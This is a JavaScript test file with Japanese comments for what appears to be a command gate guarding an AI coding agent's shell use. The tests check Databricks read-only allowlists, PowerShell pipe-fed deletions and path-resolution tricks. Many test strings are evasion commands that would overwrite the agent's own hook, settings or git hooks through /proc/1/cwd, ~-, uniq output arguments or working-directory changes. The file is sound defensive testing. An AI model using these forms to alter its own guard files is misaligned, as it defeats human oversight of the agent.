    `databricks jobs list "$X" | head ${crlf}-5`];
  for (const text of continued) { stays('bash', text); stays('powershell', text); staysAnyShell(text); }
  // 逆斜線と LF の行継続と、CRLF の改行は今までどおり読める。
  assertRelieved('bash', `databricks jobs list "$X" | head ${READ_BS}${READ_NL}-5`, { product: PRODUCT });
  assertRelieved('bash', `databricks jobs list "$X"${READ_CR}${READ_NL}databricks jobs get "$Y"${READ_CR}${READ_NL}`, { product: PRODUCT });
  // (14) for の変数の名前に、zsh が特別に扱う小文字の変数を置く形。名前は閉じた一覧（小文字 1 字と、決まった名前）だけを通す。
  for (const text of ['for module_path in /tmp/x; do databricks jobs list $commands; done', 'for module_path in /tmp/x; do echo $commands; done; databricks jobs list "$X"',
    'for module_path in $d; do databricks jobs list "$functions"; done', 'for fpath in /tmp/x; do databricks jobs list $s | head; done', 'for cdpath in /tmp/x; do databricks jobs list $s; done',
    'for manpath in /tmp/x; do databricks jobs list $s; done', 'for histchars in abc; do databricks jobs list $s; done',
    ...['path', 'status', 'prompt', 'commands', 'functions', 'aliases', 'argv', 'options', 'ab', 's1', 's_', 'tables', 'my_schema'].map(name => `for ${name} in a b; do databricks jobs list $s; done`)]) {
    stays('bash', text); staysAnyShell(text);
  }
  // (15) 受け手の uniq の位置引数（uniq 入力 出力 の 2 つ目はファイルへ書く）。短い旗だけを認める。
  for (const receiver of ['uniq - tools/agent-hook.mjs', 'uniq - .git/hooks/pre-push', 'uniq - .claude/settings.json', 'uniq - product.config.json', 'uniq - x.sh', 'uniq -', 'uniq in.txt', 'uniq -c x.txt',
    'uniq -f 1', 'uniq --count', 'uniq "-c" x', 'sort | uniq - x.sh']) {
    const text = `databricks jobs list "$X" | ${receiver}`;
    stays('bash', text); stays('powershell', text); staysAnyShell(text);
  }
  assert.equal(READ_SECOND_NAMED.length + READ_REBIND_BASH.length + READ_UNLISTED_BASH.length + READ_UNLISTED_POWERSHELL.length + READ_OVERSTOP_WORDS.length + READ_UNLISTED_CMD.length, 155);
  // 別の組がある形は、後ろの文（rm・git）が閉じた一覧に無いので証明しない。削除・git の組でも承認になる（databricks の組が無くても ask）。
  for (const [text, other] of [[READ_STILL_BASH[23], 'delete'], [READ_STILL_BASH[24], 'git']]) {
    const result = gateOf(text, { product: PRODUCT });
    assert.equal(result.action, 'ask', show(result));
    assert.ok(result.groups.some(group => group.id === other), `${label('bash', text)} → ${show(result)}`);
  }
});

// 要件書の「読むだけの対」の表の写し（実装の一覧 DATABRICKS_READ と別に持ち、数と中身を照らす）。「命令群: 操作 …」の形。
const READ_DOC_TABLE = [
  'alerts: list get',
  'alerts-legacy: list get',
  'apps: list get get-permissions get-permission-levels get-deployment list-deployments get-update',
  'artifact-allowlists: get',
  'auth: profiles',
  'bundle: validate summary schema',
  'catalogs: list get',
  'clean-room-asset-revisions: list get',
  'clean-room-assets: list get',
  'clean-room-auto-approval-rules: list get',
  'clean-room-task-runs: list',
  'clean-rooms: list get',
  'cluster-policies: list get get-permissions get-permission-levels',
  'clusters: list get get-permissions get-permission-levels spark-versions list-node-types list-zones',
  'connections: list',
  'consumer-fulfillments: list get',
  'consumer-installations: list',
  'consumer-listings: list get',
  'consumer-personalization-requests: list get',
  'consumer-providers: list get',
  'current-user: me',
  'dashboards: list get',
  'data-sources: list',
  'entity-tag-assignments: list get',
  'experiments: get-permissions get-permission-levels',
  'external-locations: list get',
  'fs: ls',
  'functions: list get',
  'git-credentials: list get',
  'global-init-scripts: list',
  'grants: get get-effective',
  'groups: list get',
  'groups-v2: list get',
  'instance-pools: list get get-permissions get-permission-levels',
  'instance-profiles: list',
  'ip-access-lists: list get',
  'jobs: list get get-permissions get-permission-levels get-run list-runs',
  'knowledge-assistants: get-permissions get-permission-levels',
  'lakeview: list get',
  'libraries: cluster-status all-cluster-statuses',
  'metastores: list get current summary',
  'model-registry: get-permissions get-permission-levels',
  'model-versions: list get',
  'notification-destinations: list',
  'online-tables: get',
  'permissions: get get-permission-levels',
  'pipelines: get get-permissions get-permission-levels get-update list-updates list-pipelines',
  'policy-families: list get',
  'provider-exchange-filters: list',
  'provider-exchanges: list get',
  'provider-files: list',
  'provider-listings: list get',
  'provider-personalization-requests: list',
  'provider-provider-analytics-dashboards: get',
  'provider-providers: list get',
  'providers: list get',
  'quality-monitors: get',
  'queries: list get',
  'queries-legacy: list get',
  'recipient-federation-policies: list',
  'recipients: list get',
  'registered-models: list get',
  'repos: list get get-permissions get-permission-levels',
  'schemas: list get',
  'secrets: list-scopes list-secrets list-acls get-acl',
  'service-principals: list get',
  'service-principals-v2: list get',
  'serving-endpoints: list get get-permissions get-permission-levels',
  'shares: list get',
  'storage-credentials: list get',
  'supervisor-agents: get-permissions get-permission-levels',
  'system-schemas: list',
  'tables: list get exists list-summaries',
  'users: list get get-permissions get-permission-levels',
  'users-v2: list get get-permissions get-permission-levels',
  'vector-search-endpoints: get-permissions get-permission-levels',
  'volumes: list read',
  'warehouses: list get get-permissions get-permission-levels get-workspace-warehouse-config',
  'workspace: list get-permissions get-permission-levels get-status',
  'workspace-bindings: get',
];
// 名前は読むだけに見えるが、中身を返すか応答の中身が help で分からないので入れない対。
const READ_DOC_EXCEPT = ['global-init-scripts get', 'connections get', 'notification-destinations get', 'provider-files get'];

test('読むだけの databricks AC-3: 読むだけの対の全部（CLI v1.6.0 に実在して分類できた 80 命令群の 182 対）に変数を付けた形は何もせず、入れない 4 対と実在しない対は ask', () => {
  // 数の固定（要件書の表・実装の一覧・この試験の写しのどれかだけを変えると落ちる）。
  const table = READ_DOC_TABLE.map(line => { const [group, verbs] = line.split(': '); return [group, verbs.split(' ')]; });
  assert.equal(table.length, 80);
  assert.equal(new Set(table.map(([group]) => group)).size, 80, '命令群の重複');
  assert.deepEqual(Object.keys(DATABRICKS_READ).sort(), table.map(([group]) => group).sort());
  for (const [group, verbs] of table) assert.deepEqual([...DATABRICKS_READ[group]], verbs, group);
  const pairs = table.flatMap(([group, verbs]) => verbs.map(verb => `${group} ${verb}`));
  assert.equal(pairs.length, 182);
  assert.equal(new Set(pairs).size, 182, '対の重複');
  // どの命令群でも見る 4 操作（list・get・get-permissions・get-permission-levels）のうち実在して分類できた対が 151、命令群を限った対が 31。
  const common = new Set(['list', 'get', 'get-permissions', 'get-permission-levels']);
  assert.equal(pairs.filter(pair => common.has(pair.split(' ')[1])).length, 151);
  for (const pair of pairs) {
    for (const [shell, text] of [['bash', `databricks ${pair} "$X" --profile DEV`], ['powershell', `databricks ${pair} $X --profile DEV`]]) {
      const result = gateOf(text, { shell, product: PRODUCT });
      assert.equal(result.action, 'none', `${label(shell, text)} → ${show(result)}`);
    }
  }
  assert.equal(READ_DOC_EXCEPT.length, 4);
  for (const pair of [...READ_DOC_EXCEPT, ...READ_ABSENT]) {
    assert.ok(!pairs.includes(pair), `${pair} が読むだけの対に入っている`);
    assertGated('bash', `databricks ${pair} "$X" --profile DEV`, { product: PRODUCT });
    assertGated('powershell', `databricks ${pair} $X --profile DEV`, { product: PRODUCT });
  }
  // 3 語以上の道・大文字・一覧に無い操作は証明しない。
  for (const text of ['databricks account groups list "$X"', 'databricks settings workspace-conf get "$X"', 'databricks Tables List "$X"', 'databricks tables delete "$X"',
    'databricks jobs list-all "$X"', 'databricks query-history list "$X"', 'databricks tokens list "$X"', 'databricks clusters events "$X"',
    'databricks jobs constructor "$X"']) assertGated('bash', text, { product: PRODUCT });
});

test('読むだけの databricks AC-5: 大きさの上限を超えた入力の判定と dangerOf の返す組は、読むだけの databricks の呼び出しでも変わらない', () => {
  // dangerOf は操作を問わず databricks の組を返す（表は変えていない）。
  for (const loose of [true, 'name']) {
    assert.ok(dangerOf('databricks tables list main "$S" --profile DEV', { loose }).groups.some(group => group.id === 'databricks'), `loose: ${loose}`);
  }
  // 上限の外（段の数）へ延ばした読むだけの呼び出しは、今までどおり対話では ask・無人では deny（証明は上限の内側だけ）。
  const long = `${'true; '.repeat(LIMITS.segments + 1)}databricks tables list main "$S" --profile DEV`;
  const talk = gateOf(long, { product: PRODUCT });
  assert.equal(talk.oversize, true, show(talk));
  assert.equal(talk.action, 'ask', show(talk));
  assert.ok(talk.groups.some(group => group.id === 'databricks'), show(talk));
  assert.equal(gateOf(long, { product: PRODUCT, unattended: true }).action, 'deny');
});

test('読むだけの databricks AC-7: 二重引用の中に変数を並べ、書けない字で終わる入力でも、証明の走査は入力の長さに比例する時間で終わる', () => {
  // 選択の重なる繰り返しの正規表現は、この形で指数的に後戻りした（$a1 を 22 個で 62 ms、1 個ごとに約 2 倍。長い名前の変数 6 個と (x) で 45 ms、1 個ごとに約 10 倍）。
  // 後戻りが戻ると判定が終わらないので、別のプロセスで時間の上限を付けて確かめる。
  const code = [
    'const { gateOf } = await import(process.argv[1]);',
    'const q = String.fromCharCode(34);',
    "const names = ['$CATALOG_NAME', '$SCHEMA_NAME', '$TABLE_PREFIX', '$ENVIRONMENT', '$REGION_NAME', '$TARGET_NAME', '$OWNER_GROUP'];",
    "const many = Array.from({ length: 20 }, (_, index) => names[index % names.length]).join(' ');",
    "const inputs = ['databricks jobs list ' + q + '$a1'.repeat(40) + '!' + q, 'databricks jobs list ' + q + '$a1'.repeat(4000) + '!' + q,",
    "  'databricks tables list main ' + q + many + ' (x)' + q, 'databricks jobs list ' + q + '${a1}'.repeat(3000) + '!' + q];",
    'const rows = [];',
    "for (const text of inputs) for (const shell of ['bash', 'powershell', 'cmd']) {",
    '  const from = performance.now();',
    '  const { action } = gateOf(text, { shell, product: { frozen: [] } });',
    '  rows.push({ shell, action, ms: performance.now() - from });',
    '}',
    'console.log(JSON.stringify(rows));',
  ].join(ch(10));
  const module = new URL('../tools/lib/command-gate.mjs', import.meta.url).href;
  const result = spawnSync(process.execPath, ['--input-type=module', '-e', code, module], { encoding: 'utf8', timeout: 30000 });
  assert.equal(result.status, 0, `判定が時間の上限（30 秒）の内に終わらなかったか、失敗した: ${result.error?.message ?? result.stderr}`);
  const rows = JSON.parse(result.stdout);
  assert.equal(rows.length, 12);
  for (const row of rows) {
    assert.ok(row.ms < 2000, `${row.shell}: ${row.ms.toFixed(0)} ms`);
    // 書けない字（!・括弧）のある引用なので、bash と PowerShell の読み方では証明せず、今までどおり ask。
    if (row.shell !== 'cmd') assert.equal(row.action, 'ask', JSON.stringify(row));
  }
});

// ---- パイプの入力を受ける書き込み（対象を読み切れない）----
// PowerShell の受け手 6 つ（Remove-Item・Move-Item・Rename-Item・Clear-Content・Set-Content・Add-Content と別名）は、引数に対象が無い時、
// パイプの値を -Path・-LiteralPath に束縛して書き込む・消す。前の段から対象を読めない形は、新しい印にし、受け手の名前を組にも数える。
test('対象を読めないパイプの入力を受ける書き込みは、対話では ask・無人では deny にし、理由に新しい印の名前と書き直しの案内を入れる', () => {
  for (const text of ['Get-Content list.txt | Remove-Item', '$x | Move-Item -Destination apps/', 'Get-ChildItem apps | ForEach-Object { $_ } | Clear-Content',
    'gci apps | Select-Object -ExpandProperty FullName | ri', 'gi apps/*.txt | Remove-Item', 'gci -Name | ri', 'Get-Content list.txt | sc -Value x',
    'Get-Content list.txt | ac -Value x', 'Get-Content list.txt | ren -NewName y', 'Get-Content list.txt | MOVE-ITEM -Destination y',
    // 今の場所の下と決まらないフォルダー（.. を含む・~・絶対パス）を -Filter・-Include で絞らずに渡す一覧は、根を知らない関門では読み切れない。
    'gci ~ | ri', 'gci .. | ri', 'gci .. -Recurse | ri', 'gci C:/temp/x -Recurse | ri', 'gci /tmp/x | Remove-Item', 'gci ../x -Force | Clear-Content', 'gci apps/../.. | del',
    // パスを出す段・一覧の段がさらに前の段からパイプの値を受ける形は、受け取ったフォルダーを読めない。
    "'tools' | gci -Filter agent-hook.mjs | ri", 'gi tools | gci -Filter agent-hook.mjs | ri', 'Resolve-Path tools | gci -Filter agent-hook.mjs | ri', "'.claude' | gci -Filter settings.json | ri", "'tools' | Get-ChildItem -Filter *.mjs | Move-Item -Destination tmp/", "'tools' | gci -Filter agent-hook.mjs | Set-Content -Value x", 'gci -Filter tools | gci -Filter agent-hook.mjs | ri', "'../tools' | gci | ri", 'gi ../tools | gci | ri', "'..' | gci | ri", "'tools/agent-hook.mjs' | Get-Item | ri", "'tools/agent-hook.mjs' | Convert-Path | ri",
    // -Filter の < > " は Win32 の照合で別の働きをするので、どれが出るかを読み切れない。
    "gci -Filter 'AGENTS<' | ri", "gci tools -Filter 'agent-hook>mjs' | ri", "gci -Filter 'tools\"' | ri"]) {
    for (const product of [null, PRODUCT]) {
      assertGated('powershell', text, { product });
      const talk = gateOf(text, { shell: 'powershell', product });
      assert.ok(talk.marks.includes(MARKS.pipe), `${text}: ${show(talk)}`);
      assert.ok(talk.groups.some(group => group.id === 'pipe-write'), `${text}: ${show(talk)}`);
      assert.match(talk.reason, /パイプの入力を受ける書き込み（対象を読み切れない）/, text);
      assert.match(talk.reason, /対象のパスを引数に書くか、`Get-Item パス \| …` の形で書き直せば自動で判定できます/, text);
    }
  }
  // シェルの分からないツール（3 つの読み方）でも、PowerShell の読み方で承認に回す。
  assert.equal(gateOfShells('Get-Content list.txt | Remove-Item').action, 'ask');
  assert.equal(gateOfShells('Get-Content list.txt | Remove-Item', { unattended: true }).action, 'deny');
});

test('前の段から対象を読めるパイプの入力・引数に対象のある受け手・範囲外の受け手・bash のパイプは、関門では何もしない', () => {
  // 「gci dist -Recurse | ri」は、この判定では何も決めない。hook の最終の判定は、フォルダーごとの削除（command-policy）で deny になる。
  for (const text of ['Get-ChildItem apps | Select-Object Name', 'Get-ChildItem apps -Recurse -Filter *.ts | Select-Object -First 20 FullName,Length',
    'Get-Content a.txt -Encoding utf8 | Select-Object -First 5', 'gci tmp | Remove-Item', 'gci tmp -Filter *.log | ri', 'gci -Filter *.log | ri',
    "'apps/old.txt' | Remove-Item", 'gi apps/a.txt | Move-Item -Destination apps/archive/', 'Get-Content a.txt | Set-Content b.txt',
    "'tools/agent-hook.mjs' | Set-Content apps/x.txt", "'x' | Out-File apps/out.txt", 'gci dist -Recurse | ri',
    'Get-ChildItem | Select-Object Name', 'Get-ChildItem | Where-Object Length -gt 0 | Sort-Object Name', 'Get-Content x | Select-String y',
    // 読める前の段の保護したパスは細かい判定（edit-records の productShellDenial）が deny にする。関門は印を付けない。
    'Get-Item tools/agent-hook.mjs | Remove-Item', "'.claude/settings.json' | Remove-Item",
    // 根の外・祖先の一覧でも、-Filter・-Include で絞った形は細かい判定（根の中の保護したパス・どこでも守る名前）に任せる。
    'gci C:/temp/x -Filter *.log | ri', 'gci .. -Recurse -Filter agent-hook.mjs | ri', 'gci ~ -Force -Filter .databrickscfg | ri']) {
    for (const product of [null, PRODUCT]) assertNone('powershell', text, { product });
  }
  for (const text of ['ls | grep x', 'echo a | rm']) assertNone('bash', text);
});

test('パイプの入力を受ける書き込みを 300 段並べた入力の関門の判定が 2 秒未満で返る', () => {
  for (const text of [Array.from({ length: 300 }, (_, index) => `'d${index}' | `).join('') + 'Remove-Item', Array.from({ length: 300 }, () => 'gci x | Sort-Object | ').join('') + 'Remove-Item']) {
    for (const unattended of [false, true]) {
      const started = performance.now();
      const result = gateOf(text, { shell: 'powershell', product: PRODUCT, unattended });
      const elapsed = performance.now() - started;
      assert.ok(elapsed < 2000, `${Math.round(elapsed)}ms`);
      assert.notEqual(result.action, 'none', show(result));
    }
  }
});

// ---- 場所が決まらない書き込み先と、前置きの \??\（書き込み先を実体の場所に直す判定の、関門の側） ----
// 細かい判定（edit-records.mjs）は、bash の ~+・/proc/self/cwd・/proc/self/root・/proc/cygdrive を今の場所・根に読み替えて書き込み先を確かめる。
// 読み替えられない書き方（~-・~名前・~数字、/proc/ の下のほかの場所）は、シェルと OS が実行の時に決める場所なので、関門が印にする。
test('印: bash の場所が決まらない書き方（~-・~名前・~数字・/proc/ の下のほかの場所）で始まる書き込み先に印を付け、読むだけ・読み替えられる形・引用した ~ には付けない', () => {
  const marks = (text, shell = 'bash') => scanCommand(text, { shell }).marks;
  // リダイレクト先（読む < を除く。>& の先も見る）。
  for (const text of ['echo x > ~-/tools/agent-hook.mjs', 'echo x >> ~-/notes.txt', 'echo x 2> ~root/err.log', 'echo x &> ~2/out.txt', 'echo x >| ~+1/out.txt', 'echo x >& ~-/out.txt', 'cat <> ~-/x',
    'echo x > /proc/1/cwd/tools/agent-hook.mjs', 'echo x > /proc/self/fd/1', 'echo x > /proc/thread-self/cwd/x', 'echo x > /proc/SELF/cwd/x',
    // 字の上で直すと /proc/ の下に届く形。相対は .. の後ろが proc/数字・proc/self などの時。
    'echo x > /c/../proc/1/cwd/x', 'echo x > ../../proc/1/cwd/x', 'echo x > /proc/self/root/proc/1/cwd/x']) {
    assert.ok(marks(text).has(MARKS.unplaced), text);
  }
  // 書き込みの語の段の引数（名前=値 の値も）と、細かい判定が書込み先を読む sed・perl（その場で書き換える旗がある時）・git（ファイルを書き換える操作の時）の段の引数。
  // /proc/ の形は、引用した語の中でも、名前が変数の名前の形でない --output= の値でも見る（字のままで、その場所を指す）。
  for (const text of ['cp src/a.txt ~-/tools/', 'rm ~-/x', 'mv a.txt ~someone/x', 'tee ~-/x', 'touch ~9', 'ln -s a /proc/1/root/x', 'dd if=a of=~-/x', 'dd if=a of=/proc/1/cwd/x',
    'curl --output=/proc/1/cwd/x https://example.com/x', 'curl "--output=/proc/1/cwd/x" https://example.com/x', "dd if=a 'of=/proc/1/cwd/x'",
    'sed -i s/a/b/ ~-/x', 'sed --in-place=.bak s/a/b/ ~-/x', 'perl -pi -e s/a/b/ ~-/x',
    'git -C ~- checkout -- a.txt', 'git -C ~-/repo rm a.txt', 'git -C ~- clean -fdx', 'git restore ~-/a.txt', 'git mv a.txt ~someone/b.txt', 'rm ../proc/self/x']) {
    assert.ok(marks(text).has(MARKS.unplaced), text);
  }
  // 付けない形: 読むだけの道具の引数と読むリダイレクト、その場で書き換える旗の無い sed・perl、ファイルを書き換える操作の無い git、
  // 今の場所・根に読み替えられる書き方、自分のホーム、引用した ~（字のままの名前）、/dev/null、隣の proc という名前のフォルダー、proc の字を含むだけの名前、fd の複製。
  for (const text of ['cat ~-/x', 'cat /proc/cpuinfo', 'ls ~root', 'cat < ~-/x', 'grep x /proc/1/status', 'head -1 /proc/self/environ', 'sed -n 1p ~-/x', 'perl -ne print ~-/x',
    'git -C ~-/repo status', 'git -C ~- log --oneline', 'git -C ~-/repo push origin main', 'git diff ~-/a.txt',
    'echo x > ~+/tools/x', 'echo x > /proc/self/cwd/tools/x', 'cp a /proc/self/root/c/x', 'rm ~+/x', 'echo x > ~/notes.txt', 'rm ~/x',
    "rm '~$report.docx'", 'rm "~-/x"', "echo x > '~-/notes.txt'", "rm '~root'", 'echo x > /dev/null', 'npm test 2> /dev/null',
    'cp a ../proc/data.txt', 'rm src/proc/1/x', 'echo x > /tmp/process.log', 'echo x >&2', 'npm test > test.log 2>&1',
    // 名前=値 の値の ~ は、bash が広げる形（引用していない、変数の名前の形の 名前=~…）の時だけ見る。広げない形は字のままの名前。
    'curl --output=~-/x https://example.com/x', 'tar -xf a.tar --exclude=~backup -C src', "dd if=a 'of=~-/x'", 'dd if=a "of=~-/x"', 'dd if=a of="~-/x"',
    'curl -s -o src/a.json "https://example.com/api?user=~bob"', "curl -s -o src/a.json 'https://example.com/api?user=~bob&x=1'"]) {
    assert.ok(!marks(text).has(MARKS.unplaced), text);
  }
  // bash の読み方だけの印（PowerShell・cmd の ~- は別の意味）。
  assert.ok(!marks('Set-Content -Path ~-/x -Value x', 'powershell').has(MARKS.unplaced));
  assert.ok(!marks('echo x > ~-\\x', 'cmd').has(MARKS.unplaced));
  // 印は、危険な語の組と一緒の時だけ承認になる（守る場所の語・消す語・git・databricks など、組の種類は選ばない）。
  assertGated('bash', 'echo x > ~-/tools/agent-hook.mjs', { product: PRODUCT });
  assertGated('bash', 'cp src/a.txt /proc/1/cwd/tools/agent-hook.mjs', { product: PRODUCT });
  assertGated('bash', 'dd if=src/a.txt of=~-/tools/agent-hook.mjs', { product: PRODUCT });
  assertGated('bash', 'rm ~-/x');
  assertGated('bash', 'git push origin main 2> ~-/err.log');
  for (const text of ['echo x > ~-/notes.txt', 'cp src/a.txt /proc/1/cwd/out.txt', 'cat /proc/cpuinfo', 'echo x > ~+/notes.txt', 'echo x > /proc/self/cwd/notes.txt',
    // 読むだけの sed・git と、bash が広げない位置の ~ は、ほかの段に消す語や守る場所の語があっても印にしない（直す前と同じ none）。
    'sed -n 1p ~-/tools/agent-hook.mjs; rm src/a.txt', 'git -C ~-/repo status; rm src/a.txt', 'curl -s -o src/a.json "https://example.com/api?user=~bob"; rm src/b.txt']) assertNone('bash', text, { product: PRODUCT });
});

test('印: cd の行き先が、字の上で直すと /proc/ の下の場所が決まらない所に届く形（/c/../proc/1/cwd・../../proc/1/cwd）は「場所の変化が確定しない」', () => {
  const marks = (text, shell = 'bash') => scanCommand(text, { shell }).marks;
  for (const text of ['cd /c/../proc/1/cwd/tools && npm test', 'cd /cygdrive/c/../../proc/1/cwd && npm test', 'cd ../../proc/1/cwd && npm test', 'cd ../proc/self/fd && npm test',
    // 今までも印の形（/x/ でない / 始まり、~ 始まり）。
    'cd /proc/1/cwd && npm test', 'cd /proc/self/cwd/tools && npm test', 'cd ~-/tools && npm test', 'cd ~+/tools && npm test']) {
    assert.ok(marks(text).has(MARKS.place), text);
  }
  // 付けない形: ドライブの下の proc という名前、隣の proc・process、相対の proc。
  for (const text of ['cd /c/projects/x && npm test', 'cd /c/proc/1 && npm test', 'cd ../proc && npm test', 'cd ../process/x && npm test', 'cd src/proc/1 && npm test', 'cd ../proc/data && npm test']) {
    assert.deepEqual([...marks(text)], [], text);
  }
});

// PowerShell の相対の provider の表記（FileSystem::名前）は、PowerShell の今の場所ではなく、プロセスの作業フォルダーから読まれる。同じ入力に
// プロセスの作業フォルダーを変える語があると、書き込み先の場所を確かめられないので、関門は「場所の変化が確定しない」の印にする
// （細かい判定は、読めた書込み先を、守る場所かどうかに関係なく止める。tests/edit-records.test.mjs の「プロセスの作業フォルダーを変える書き方」）。
test('印: プロセスの作業フォルダーを変える語（[Environment]::CurrentDirectory への代入・SetCurrentDirectory・名前で指す反射）と、相対の provider の表記（FileSystem::名前）が同じ入力にある形は「場所の変化が確定しない」。値を読むだけ・この語だけ・相対の provider の表記が無い形には付けない', () => {
  const marks = (text, shell = 'powershell') => scanCommand(text, { shell }).marks;
  const tools = "'C:\\w\\tools'";
  for (const text of [
    `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, `[System.Environment]::CurrentDirectory = ${tools}; Set-Content -LiteralPath 'FileSystem::agent-hook.mjs' -Value x`,
    `[IO.Directory]::SetCurrentDirectory(${tools}); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, `[System.IO.Directory]::SetCurrentDirectory("C:\\w\\tools"); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`,
    "[Environment]::CurrentDirectory = 'C:\\w\\src'; Set-Content -Path 'FileSystem::..\\tools\\agent-hook.mjs' -Value x", "[Environment]::CurrentDirectory = 'C:\\w\\.git'; Set-Content -Path 'FileSystem::config' -Value x",
    // 書き方の違い: 空白なし・改行・大文字小文字・変数の値・+=・名前の引用。
    `[Environment]::CurrentDirectory=${tools};Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, `[environment]::currentdirectory = ${tools}\nSet-Content -Path "FileSystem::agent-hook.mjs" -Value x`,
    "[Environment]::CurrentDirectory = $d; Set-Content -Path 'FileSystem::config' -Value x", "[Environment]::CurrentDirectory += '\\tools'; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x",
    `[Environment]::'CurrentDirectory' = ${tools}; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`,
    // 名前で指す反射・設定のメソッドを直接呼ぶ形・COM の同じ名前のプロパティ（値を読むだけと分かる形でない CurrentDirectory）。
    `[Environment].GetProperty('CurrentDirectory').SetValue($null, ${tools}); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, `[Environment].GetMethod('set_CurrentDirectory').Invoke($null, @(${tools})); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`,
    `[Environment].InvokeMember('CurrentDirectory', 'SetProperty', $null, $null, @(${tools})); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, `[Environment]::set_CurrentDirectory(${tools}); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`,
    `(New-Object -ComObject WScript.Shell).CurrentDirectory = ${tools}; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`,
    // provider の表記の違い（Microsoft.PowerShell.Core\ を付けた形・重ねた形・ドライブだけの名前・点で始まるドライブ相対）と、変数への代入・リダイレクト。
    `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path 'Microsoft.PowerShell.Core\\FileSystem::agent-hook.mjs' -Value x`, `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path 'FileSystem::FileSystem::agent-hook.mjs' -Value x`,
    `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path 'FileSystem::C:agent-hook.mjs' -Value x`, `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path 'FileSystem::C:.\\agent-hook.mjs' -Value x`,
    `[Environment]::CurrentDirectory = ${tools}; \${FileSystem::agent-hook.mjs} = 'x'`, `[Environment]::CurrentDirectory = ${tools}; 'x' > 'FileSystem::agent-hook.mjs'`,
  ]) assert.ok(marks(text).has(MARKS.place), text);
  // 別のシェルの読み方でも、入力の文字列で見る（bash・cmd から起こした PowerShell に渡す文字列の中）。
  assert.ok(marks(`pwsh -Command "[Environment]::CurrentDirectory = 'tools'; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x"`, 'bash').has(MARKS.place));
  assert.ok(marks(`powershell -Command "[Environment]::CurrentDirectory = 'tools'; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x"`, 'cmd').has(MARKS.place));
  // 付けない形: 値を読むだけ・比べるだけ、この語だけ、相対の provider の表記が無い（表記なし・絶対の表記）、この語が無い。
  for (const text of ['[Environment]::CurrentDirectory', '$d = [Environment]::CurrentDirectory; Write-Output $d', "$d = [Environment]::CurrentDirectory; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x",
    `if ([Environment]::CurrentDirectory -eq ${tools}) { Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x }`, `[Environment]::CurrentDirectory = ${tools}`, `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path agent-hook.mjs -Value x`,
    `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path 'FileSystem::C:\\w\\src\\m.txt' -Value x`, `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path 'FileSystem::\\\\server\\share\\m.txt' -Value x`,
    `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path 'FileSystem::FileSystem::C:\\w\\src\\m.txt' -Value x`, "Set-Content -Path 'FileSystem::tools\\agent-hook.mjs' -Value x", "Set-Location src; Set-Content -Path 'FileSystem::notes.txt' -Value x",
    '[Environment]::CurrentDirectory = (Get-Location).Path; dotnet build', '[System.IO.Directory]::SetCurrentDirectory($PWD); dotnet test',
    // 値を読むだけと分かる形（GetCurrentDirectory・get_CurrentDirectory・後ろが代入でない ::CurrentDirectory）と、相対の provider の表記。
    "$d = [IO.Directory]::GetCurrentDirectory(); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x", "$d = [Environment]::get_CurrentDirectory(); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x",
    "[Environment]::CurrentDirectory | Set-Content -Path 'FileSystem::agent-hook.mjs'", `[Environment].GetProperty('CurrentDirectory').SetValue($null, ${tools}); Set-Content -Path agent-hook.mjs -Value x`]) {
    assert.ok(!marks(text).has(MARKS.place), text);
  }
  assert.ok(!marks('grep -n "CurrentDirectory =" tools/lib/command-gate.mjs', 'bash').has(MARKS.place));
  // 印は、危険な語の組（守る場所の語と書き込みの語など）と一緒の時だけ承認になる。
  assertGated('powershell', `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, { product: PRODUCT });
  assertGated('powershell', `[System.Environment]::CurrentDirectory = ${tools}; Set-Content -LiteralPath 'FileSystem::agent-hook.mjs' -Value x`, { product: PRODUCT });
  assertGated('powershell', `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path 'FileSystem::FileSystem::agent-hook.mjs' -Value x`, { product: PRODUCT });
  assertGated('powershell', `[IO.Directory]::SetCurrentDirectory(${tools}); Set-Content -Path 'FileSystem::agent-hook.mjs' -Value x`, { product: PRODUCT });
  // 組が無い形（名前の側に守る場所の語が無い）は、関門では none のまま（細かい判定が止める）。印の無い形も none のまま。
  for (const text of ["[Environment]::CurrentDirectory = 'C:\\w\\src'; Set-Content -Path 'FileSystem::m.txt' -Value x", `[Environment]::CurrentDirectory = ${tools}; Set-Content -Path agent-hook.mjs -Value x`,
    '$d = [Environment]::CurrentDirectory; Write-Output $d', '[Environment]::CurrentDirectory = (Get-Location).Path; dotnet build', `[Environment]::CurrentDirectory = ${tools}`]) {
    assertNone('powershell', text, { product: PRODUCT });
  }
  for (const text of ['echo "CurrentDirectory = FileSystem::x" > src/note.txt', 'grep -n "CurrentDirectory =" tools/lib/command-gate.mjs']) assertNone('bash', text, { product: PRODUCT });
});

test('印: 前置きの \\??\\ の後ろがドライブでない形（\\??\\UNC\\…・\\??\\Volume{…}\\… など）は「遠い場所を指すパス」で、後ろがドライブの形と / 始まりの /??/ は印にしない', () => {
  const marks = (text, shell = 'bash') => scanCommand(text, { shell }).marks;
